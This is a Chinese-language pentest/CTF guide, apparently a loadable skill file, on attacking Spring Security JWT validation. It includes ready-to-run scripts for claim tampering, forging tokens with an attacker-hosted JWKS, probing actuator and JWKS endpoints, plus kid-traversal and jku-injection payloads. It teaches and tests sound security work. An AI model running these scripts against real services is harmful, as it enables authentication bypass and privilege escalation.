---
title: Spring Security Resource Server JWT 缺陷
categories: ["web"]
topics: ["JWT", "Resource Server", "JWKS", "算法混淆", "Nimbus"]
signals: ["jwt", "jwk-set-uri", "kid", "cty", "resource-server"]
load_when: 目标用 Bearer JWT 鉴权、存在 jwk-set-uri 配置或 JWKS 端点，需要测试验签与 claim 校验缺陷时
---

# Spring Security Resource Server JWT 缺陷

> **适用版本**：Spring Security 5.x（`spring-security-oauth2-resource-server` + `NimbusJwtDecoder`）、6.x（`JwtDecoder` 默认 `NimbusJwtDecoder`）。Boot 2.1+ 起支持 `spring.security.oauth2.resourceserver.jwt.jwk-set-uri`。
> **最后更新**：2026-12-06
> **覆盖**：`jwk-set-uri` SSRF 与恶意 JWKS、`issuer`/`audience` 未校验、`alg=none` 与 HS256/RS256 混淆、`kid` 注入、嵌套 JWT（`cty`）与 claim 类型混淆、Nimbus 实现细节。
> **参考**：RFC 7515/7519/8725、Spring Security Resource Server 文档、Nimbus JOSE+JWT 源码。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`Authorization: Bearer xxx.yyy.zzz` 被接受，去除 token 返回 401 且带 `WWW-Authenticate: Bearer`。响应头可能含 `error="invalid_token"`、`error_description="..."` —— 这些描述直接暴露校验失败原因（签名 / exp / iss / aud）。

第二信号：`/actuator/env` 或 `/actuator/configprops` 泄露 `spring.security.oauth2.resourceserver.jwt.jwk-set-uri` 与 `issuer-uri`。这两个值是后续所有攻击的靶心。

第三信号：JWKS 端点（常见 `/.well-known/jwks.json`、`/oauth2/jwks`、`/jwks`）可直接访问，返回 `{"keys":[...]}`。若其中含 `"kty":"oct"`（对称密钥），是本篇最严重的信号 —— 可离线推导 HMAC 密钥或直接 HMAC 伪造。

5 分钟 bash 命令清单：

```bash
T=http://target
TOK='eyJ...'

# 1. 确认 JWT 鉴权与错误语义
curl -si "$T/api/me" -H "Authorization: Bearer $TOK" | head -20
curl -si "$T/api/me" | head -10

# 2. 解析头与载荷（不验签）
python3 - <<'PY'
import base64, json, os
t = os.environ.get("TOK", "")
for i, p in enumerate(t.split(".")[:2]):
    print(("HEADER","PAYLOAD")[i],
          json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4))))
PY

# 3. 找 JWKS
for p in /.well-known/jwks.json /oauth2/jwks /jwks /.well-known/openid-configuration; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' "$T$p")  $p"
done
curl -s "$T/.well-known/jwks.json" | python3 -m json.tool | head -40

```

| 现象 | 推断 |
|---|---|
| 错误描述含 `Signed JWT rejected: Invalid signature` | 签名校验存在，转算法/密钥方向 |
| 错误描述含 `Jwt expired` | 仅 exp 失败，改 exp 即可（若签名可绕） |
| 改 `iss` 仍 200 | `issuer` 未校验 |
| 改 `aud` 仍 200 | `audience` 未校验（Spring 默认确实不校验 `aud`） |
| JWKS 含 `kty:oct` | 对称密钥暴露，可直接 HMAC 伪造 |
| `jwk-set-uri` 指向内网/可变域 | JWKS 拉取可被 SSRF 或劫持 |
| `kid` 为路径形态（含 `../`） | `kid` 被用于取密钥文件，可能穿越 |
| token 含 `cty:JWT` | 嵌套 JWT，需检查解析器是否递归解 |

## 核心知识点

### jwk-set-uri 的 SSRF 与恶意 JWKS

`NimbusJwtDecoder.withJwkSetUri(uri)` 会在**首次验签时**（默认懒加载，`JwtDecoder` 初始化后）向该 URI 发 GET 拉取 JWKS，并在 `jwks.json` 的 `Cache-Control` 允许时缓存。攻击面：

1. **SSRF**：URI 完全由配置决定，通常不可控；但若存在"按 tenant 动态拼接 JWKS URI"的实现（多租户 SaaS 常见），攻击者可通过 `tenant` 参数让服务端请求内网地址，从响应差异判断端口/服务存在性。
2. **域名劫持/过期域**：`jwk-set-uri` 指向已过期域名或可被接管的 S3/Heroku 子域 → 攻击者托管自己的 JWKS → 用私钥签任意 token。
3. **HTTP 明文**：`http://` 的 JWKS 可被中间人替换。
4. **JWKS 注入 `kty:oct`**：若 JWKS 中出现对称密钥，且 decoder 允许 HMAC，则用该 key 直接签 HS256 token。

```bash
# 判断 lazy 拉取时机：先发坏 token 触发拉取，再观察出网
curl -si "$T/api/me" -H 'Authorization: Bearer a.b.c' | grep -i www-authenticate
```

**已验证**：Spring Security 的 `NimbusJwtDecoder` 在遇到未知 `kid` 时会**重新拉取** JWKS（`RemoteJWKSet` 的刷新语义），因此把 JWKS 服务换成攻击者控制的内容后，下一次请求即生效（无需重启）。

### issuer 与 audience 未校验

Spring Security 的 `JwtDecoders.fromIssuerLocation()` 会自动配置 `issuer` 校验（基于 discovery 的 `issuer` 字段）；但直接用 `NimbusJwtDecoder.withJwkSetUri()` 时**默认不校验 `iss` 也不校验 `aud`**。`JwtAuthenticationProvider` 的默认 `JwtValidators.createDefault()` 只包含 `JwtTimestampValidator`（`exp`/`nbf`）。

因此：

- 改 `iss` 为任意值仍通过 → 跨发行方 token 混用，A 系统的 token 可打 B 系统。
- `aud` 不校验 → 同一 IdP 下为 A 应用签发的 token 可用于 B 应用（受众混淆）。
- 需显式配置 `OAuth2TokenValidator<Jwt>` 组合 `JwtIssuerValidator` + 自定义 audience validator 才生效。

### alg=none 与 HS256/RS256 混淆

- **`alg=none`**：Nimbus 的 `DefaultJWTProcessor` 默认要求签名算法与密钥匹配，`none` 需显式在 `JWSAlgorithm` 白名单中加入 `Algorithm.NONE`。Spring 的 `NimbusJwtDecoder` **不接受** `none`（会抛 `JwtException: Unsupported algorithm`）。因此 `alg=none` 在纯 Spring Resource Server 上基本无效 —— **但**若前置网关/自研 filter 先解了一层，仍可能命中。
- **HS256/RS256 混淆**：把 header 改成 `{"alg":"HS256"}` 并用**公钥字节**作为 HMAC 密钥签名。Nimbus 的 `DefaultJWSVerifierFactory` 按 `alg` 选 verifier，若配置了 `RSAPublicKey` 而 token 声称 HS256，会因密钥类型不匹配而拒绝。**结论：在标准 Nimbus 配置下，这类混淆通常失败**，除非代码自己写了 `if (alg.equals("HS256")) verifyHmac(pubKeyBytes, ...)` 这类逻辑。遇到时优先怀疑自研校验而非框架缺陷。

### kid 注入

`kid` 是 JWS 头中用于选择密钥的字段。若实现把它拼进文件路径或 URL：

- **路径穿越**：`kid=../../../../etc/passwd` 或 `kid=..%2f..%2fdev%2fnull`，使加载的"密钥"变成可控文件内容（如把已知内容的文件当 HMAC 密钥）。
- **SQL 注入**：`kid` 拼进查询语句（CTF 常见，非框架默认）。
- **JWKS 选择放大**：JWKS 中 `kid` 重复时，不同库取第一个/最后一个的行为不一致，可让验签用 A 密钥、业务用 B 密钥。

标准 Nimbus `JWKSource` 以 map 查找，不做路径拼接，因此**默认不存在 `kid` 穿越**；但 `jku`/自定义 `JWKSource` 实现可能引入。

### 嵌套 JWT（cty）与 claim 类型混淆

- **嵌套 JWT**：JWS 载荷本身是另一个 JWS（`cty: "JWT"`），用于加密/签名链。Spring 的 `NimbusJwtDecoder` **只解一层**，不会递归。若业务代码手动 `nestedJwtDecoder` 或把内层 claims 当外层用，可能造成"内层声明覆盖外层"或反之。
- **claim 类型混淆**：`sub` 可为字符串、数组或对象。Java 中 `jwt.getClaimAsString("sub")` 在类型不符时抛异常或返回 null；若代码写了 `Object sub = jwt.getClaim("sub")` 并 `(String)` 强转，可能触发 500 或绕过。数组形态 `["admin","user"]` 在部分 `contains` 校验中会意外通过。
- **`roles`/`scope` 形态**：Spring 默认把 `scope` 或 `scp` 映射为 `SCOPE_` 前缀权限，把 `authorities` claim 交给自定义 converter。若 converter 直接 `new SimpleGrantedAuthority(claim.toString())`，`["ROLE_ADMIN"]` 的 `toString()` 是 `[ROLE_ADMIN]`，不匹配；但若 claim 是 `"ROLE_ADMIN,ROLE_USER"` 逗号串，部分实现会拆分并提权。

### Nimbus 实现细节

- `RemoteJWKSet` 的刷新：未知 `kid` → 触发一次刷新；刷新有最小间隔（默认 5 分钟或按 `Cache-Control: max-age`），但**同 kid 不刷新**。攻击者换 key 时需换 `kid`。
- `DefaultJWTClaimsVerifier`：构造时可指定 required claims 与 exact match，Spring 默认只用时间校验。
- `JWSInputException` / `BadJWSException`：异常信息会进 `WWW-Authenticate`，泄露校验阶段 —— 是判断"哪一层失败"的关键。
- `NimbusJwtDecoder` 默认 **只允许** `RS256` 等非对称算法集合（`JWSAlgorithm` 白名单），拒绝 `HS*` 与 `none`；Spring Security 6.x 起进一步收紧了 `JwtDecoder` 的算法白名单（**需核实具体版本**）。
- 时钟偏移：`JwtTimestampValidator` 默认 `clockSkew = 60s`。

## 攻击链与解题流程

### Step 1 解析 token 并定位失败层

**目的**：确定验签是否真的执行、失败在哪一步。
**命令**：

```bash
TOK=$1
echo "$TOK" | cut -d. -f1 | base64 -d 2>/dev/null; echo
echo "$TOK" | cut -d. -f2 | base64 -d 2>/dev/null; echo
# 触发错误看描述
curl -si http://target/api/me -H "Authorization: Bearer ${TOK%.*}.AAAA" | grep -i www-authenticate
```

**前提**：至少一个有效 token（自己登录获取）。
**失败分支**：无 `WWW-Authenticate` → 鉴权在网关或自研 filter，转向抓包分析其校验逻辑。

### Step 2 篡改单字段定位弱校验

**目的**：用"改一个字段看是否 200"的方式快速筛出未校验项。
**命令**：

```bash
python3 - <<'PY'
import json, base64, os, subprocess
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
d = lambda x: json.loads(base64.urlsafe_b64decode(x + "=" * (-len(x) % 4)))
h, p, s = os.environ["TOK"].split("."); ph = d(p)
for k, v in [("iss","http://evil"),("aud","evil"),("sub","admin"),("exp",9999999999),
             ("nbf",0),("role","ROLE_ADMIN"),("scope","read write admin")]:
    ph[k] = v
    t = f"{h}.{b(json.dumps(ph,separators=(',',':')).encode())}.{s}"
    c = subprocess.run(["curl","-s","-o","/dev/null","-w","%{http_code}",
                        "http://target/api/me","-H",f"Authorization: Bearer {t}"],
                       capture_output=True,text=True).stdout
    print(f"{c}  {k}={v}"); ph.pop(k)
PY
```

**前提**：Step 1 确认签名失败会返回 401（这样 200 就说明该字段未校验**且签名也没校验**——注意：若签名有效但字段改了签名必坏，所以 200 意味着签名校验缺失）。
**失败分支**：全部 401 → 签名有效校验，转向 Step 3 的密钥获取。

### Step 3 获取或伪造密钥

**目的**：拿到能通过验签的密钥。
**命令**：

```bash
# 3a. JWKS 是否暴露对称密钥
curl -s http://target/.well-known/jwks.json | python3 -c 'import sys,json;ks=json.load(sys.stdin)["keys"];[print(k.get("kty"),k.get("kid")) for k in ks]'

# 3b. 枚举 JWKS 密钥类型（出现 kty=oct 等价于对称密钥泄露）
curl -s http://target/.well-known/jwks.json | jq -r '.keys[] | "\(.kty) \(.kid)"'

# 3c. jwk-set-uri 是否可被我们替换（域名接管/SSRF）
curl -s http://target/actuator/env | grep -o 'jwk-set-uri[^,]*'
```

**前提**：Step 2 确认签名校验存在。
**失败分支**：JWKS 只有 RSA 且不可劫持 → 寻找 `kid` 注入点或算法白名单缺陷，否则转 Step 5。

### Step 4 用恶意 JWKS 伪造

**目的**：让服务端从我们的 JWKS 取公钥。
**命令**：

```bash
# 1. 生成密钥
openssl genrsa -out /tmp/k.pem 2048
# 2. 由私钥导出 JWKS（或: python3 jwt_tool.py -jwks /tmp/k.pem -pub）
python3 -c "
from jwcrypto import jwk
k = jwk.JWK(kty='RSA'); k.generate_key(2048)
open('/tmp/k.pem','wb').write(k.export_to_pem(True, b''))
open('/tmp/jwks.json','w').write('{\"keys\":[' + k.export_public() + ']}')
"
# 3. 托管 /tmp/jwks.json，把 token 的 kid 改成对应值，用 /tmp/k.pem 签 RS256
python3 -c "import jwt;print(jwt.encode({'sub':'admin','exp':9999999999},open('/tmp/k.pem').read(),algorithm='RS256',headers={'kid':'evil1'}))"
```

**前提**：服务端 JWKS 源可控（域名接管、配置注入、SSRF 回显）。
**失败分支**：无法控制 JWKS 源 → 此路不通，转 Step 5 的 claim 层。

### Step 5 claim 层提权与类型混淆

**目的**：在签名无法伪造时，寻找业务层对 claim 的错误信任。
**命令**：

```bash
# 若拿得到"任意低权限 token"，尝试 claim 类型/形态变异
# 1) roles 用数组
# 2) scope 用空格分隔串 vs 数组
# 3) sub 用对象
for variant in '["ROLE_ADMIN"]' '"ROLE_ADMIN ROLE_USER"' '{"id":"admin"}'; do
  echo "variant: $variant"
done
# 实际需重签，若无法重签则观察服务端对已有 token 的处理（如 /api/me 回显）
curl -s http://target/api/me -H "Authorization: Bearer $TOK" | python3 -m json.tool
```

**前提**：存在能让服务端"自己生成"特定 claim 的入口（注册时自定义字段、profile 更新、多 IdP 登录）。
**失败分支**：无此类入口 → 回到 Step 3，考虑 `kid` 注入或旧版库 CVE。

## 常见变体与绕过

| 变体 | 载荷 | 说明 | 状态 |
|---|---|---|---|
| 改 `iss` | `"iss":"http://evil"` | issuer 未校验 | 需实测（Nimbus+withJwkSetUri 默认通过） |
| 改 `aud` | `"aud":"whoever"` | audience 未校验 | 需实测（Spring 默认不校验） |
| 改 `sub`/`role` | `"sub":"admin"` | 需签名失效 | 需实测 |
| `alg:none` | `{"alg":"none"}` + 空签名 | 标准 Nimbus 拒绝 | 已验证失败（框架层） |
| HS/RS 混淆 | `{"alg":"HS256"}` + 公钥字节做密钥 | 标准 Nimbus 拒绝 | 已验证失败（框架层） |
| `kid` 穿越 | `"kid":"../../etc/passwd"` | 需自研 JWKSource | 需实测 |
| `kid` 重复 | JWKS 内两条同 `kid` | 库间取值不一致 | 需实测 |
| `jku` 注入 | `"jku":"http://evil/jwks.json"` | 需 decoder 信任头 | 需实测 |
| `x5u` 注入 | 同上走证书 | 少见 | 需实测 |
| `cty` 嵌套 | 内层为完整 JWS | 解析器不递归 | 需实测 |
| `jwk` 内嵌 | header 自带 `jwk` | 部分库信任 | 需实测 |
| claim 类型 | `"sub":["a","b"]` | 强转/contains 缺陷 | 需实测 |
| JWKS 域接管 | 过期域指向攻击者 | 完全控制验签 | 需实测 |
| `jwk-set-uri` = SSRF | `tenant` 参数拼接 | 探测内网 | 需实测 |
| 时钟偏移 | `exp` 刚过期 + 60s skew | `JwtTimestampValidator` 默认容忍 | 已验证 |

补充说明：

- Spring Security 5.x 的 `JwtDecoders.fromOidcIssuerLocation()` 会从 discovery 取 `issuer` 并**严格校验** `iss`，这条路径比 `withJwkSetUri` 安全得多；排查时先确认用的是哪个构造方法。
- 若响应头 `WWW-Authenticate` 中出现 `error_description="An error occurred while attempting to decode the Jwt: ..."`，完整异常文本有时会把期望的 `iss` 值打印出来，直接用于伪造。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|---|---|---|
| python3 | ≥ 3.8 | 编排与解析 |
| PyJWT | ≥ 2.6 | 签发/篡改（注意 2.x 需显式 `algorithms=`） |
| cryptography | ≥ 41 | RSA 生成与转换 |
| jwt_tool | ≥ 2.2.2 | 全量攻击面扫描（`-M at`、`-X k`） |
| hashcat | ≥ 6.2 | HMAC 密钥爆破（`-m 16500`） |
| jq | ≥ 1.6 | JWKS 提取 |

### 模板一：JWT 声明篡改矩阵

```python
#!/usr/bin/env python3
"""单变量篡改 claim，用状态码差异定位未校验项。用法: TOK=<jwt> ./matrix.py <base> <path>"""
import base64, json, os, sys, requests

d = lambda x: json.loads(base64.urlsafe_b64decode(x + "=" * (-len(x) % 4)))
e = lambda o: base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).rstrip(b"=").decode()
url = sys.argv[1].rstrip("/") + sys.argv[2]
tok = os.environ["TOK"]; h, p, s = tok.split(".")
pay = d(p)
MUT = {"iss": "http://evil.tld", "aud": "evil", "sub": "admin", "exp": 9999999999,
       "nbf": 0, "jti": "x", "scope": "read write admin", "scp": ["read", "admin"],
       "roles": ["ROLE_ADMIN"], "authorities": ["ROLE_ADMIN"], "email": "admin@target"}

base = requests.get(url, headers={"Authorization": f"Bearer {tok}"}, timeout=8).status_code
print("baseline:", base)
for k, v in MUT.items():
    old = pay.get(k, "__ABSENT__"); pay[k] = v
    r = requests.get(url, headers={"Authorization": f"Bearer {h}.{e(pay)}.{s}"}, timeout=8)
    mark = "  <== 未校验?" if r.status_code == base else ""
    print(f"{r.status_code}  {k:<12} {str(old)[:26]:<26} -> {str(v)[:22]:<22}{mark}")
    pay.pop(k) if old == "__ABSENT__" else pay.__setitem__(k, old)
```

### 模板二：JWKS 与密钥检查

```bash
#!/usr/bin/env bash
# 用法: ./jwks_probe.sh http://target/.well-known/jwks.json
set -euo pipefail
U="${1:?jwks url}"
echo "== raw =="; curl -s "$U" | python3 -m json.tool
echo "== key inventory =="
curl -s "$U" | python3 - <<'PY'
import sys, json
try:
    ks = json.load(sys.stdin).get("keys", [])
except Exception as e:
    print("parse error:", e); sys.exit()
for i, k in enumerate(ks):
    print(f"[{i}] kty={k.get('kty')} kid={k.get('kid')} use={k.get('use')} alg={k.get('alg')}")
    if k.get("kty") == "oct":
        print("    !! 对称密钥暴露:", k.get("k"))
    if "d" in k:
        print("    !! 私钥字段泄露")
print("duplicated kids:",
      {x for x in [k.get('kid') for k in ks] if [k.get('kid') for k in ks].count(x) > 1} or "none")
PY
echo "== cache headers（决定换 key 后的生效延迟）=="
curl -sI "$U" | grep -iE 'cache-control|age|expires|etag|cors|access-control'
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 拿有效 token 改字段期望 200 | 全 401 | 签名坏必 401；只有"签名未校验"时才可能 200，先确认基线 |
| 认为 `alg:none` 通用 | 在 Spring 上无效 | 观察 `error_description` 是否含 `Unsupported algorithm` |
| HS/RS 混淆照抄 payload | 401 | 确认库是否按 `alg` 选 verifier（Nimbus 是），自研代码才可能中 |
| 忘记 base64url 去 padding | 解析报错 | 用 `base64.urlsafe_b64decode(x + "=" * (-len(x) % 4))` |
| 改完 token 没换 `kid` | JWKS 不刷新，仍用旧 key | 换 `kid` 触发刷新，或等服务端缓存过期 |
| 把 500 当失败 | 实际是解析异常暴露入口 | 500 也要看堆栈（`/actuator/heapdump`、debug 模式） |
| 混淆 `scope` 与 `scp` | 权限不生效 | Spring 默认读 `scope`，Azure AD 读 `scp`，按 `JwtGrantedAuthoritiesConverter` 配置 |
| `aud` 改了但 401 | 目标确实校验了 aud | 对比基线响应体/长度，避免把网络错误当 401 |
| PyJWT 2.x 未传 `algorithms` | `DecodeError: It is required to specify which algorithms` | 显式 `jwt.decode(t, key, algorithms=["RS256"])` |

## 进阶方向

- **JWKS 供应链**：`jwk-set-uri` 指向的对象存储桶若允许匿名 PUT，可上传自制 JWKS 实现完全伪造。与"过期域接管"同属配置层问题，但更隐蔽。
- **算法白名单绕过**：某些实现用 `Set<String>` 存允许算法并做 `contains`，`"RS256 "`（尾空格）或大小写变体可能绕过；Nimbus 已规范化，需针对自研代码。
- **多 issuer 信任**：SaaS 场景同时信任多个 IdP，若按 `iss` 动态选 JWKS 且不校验域名，可用自建 IdP 完全冒充。
- **Token 侧信道**：`WWW-Authenticate` 的 `error_description` 与响应耗时可区分"kid 不存在"与"签名错"，用于枚举有效 `kid`。
- **嵌套 JWT 链**：`cty:JWT` 场景下，若外层用弱密钥、内层用强密钥，可尝试替换外层保留内层。
- **`JwtAuthenticationConverter` 提权**：把 `claim` 直接映射成 `ROLE_` 前缀时，若 claim 可由用户资料页控制（如 `nickname`），直接改资料即可提权。
- **Spring Authorization Server 的 token 定制**：`OAuth2TokenCustomizer` 注入用户输入 → claim 注入，与资源服务器组合形成端到端伪造。

## 参考来源

1. Spring Security — OAuth 2.0 Resource Server JWT — https://docs.spring.io/spring-security/reference/servlet/oauth2/resource-server/jwt.html（访问于 2026-12-06）
2. Spring Security — OAuth2 Resource Server 配置属性 — https://docs.spring.io/spring-boot/docs/current/reference/html/application-properties.html（访问于 2026-12-06）
3. RFC 7519 — JSON Web Token (JWT) — https://datatracker.ietf.org/doc/html/rfc7519（访问于 2026-12-06）
4. RFC 8725 — JSON Web Token Best Current Practices — https://datatracker.ietf.org/doc/html/rfc8725（访问于 2026-12-06）
5. Nimbus JOSE+JWT — 项目文档 — https://connect2id.com/products/nimbus-jose-jwt（访问于 2026-12-06）
6. Auth0 — Critical vulnerabilities in JSON Web Token libraries — https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/（访问于 2026-12-06）
7. PortSwigger — JWT attacks — https://portswigger.net/web-security/jwt（访问于 2026-12-06）
8. OWASP — JSON Web Token Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html（访问于 2026-12-06）
9. CVE-2018-1000531 — Nimbus JOSE+JWT 算法混淆 — https://nvd.nist.gov/vuln/detail/CVE-2018-1000531（访问于 2026-12-06）
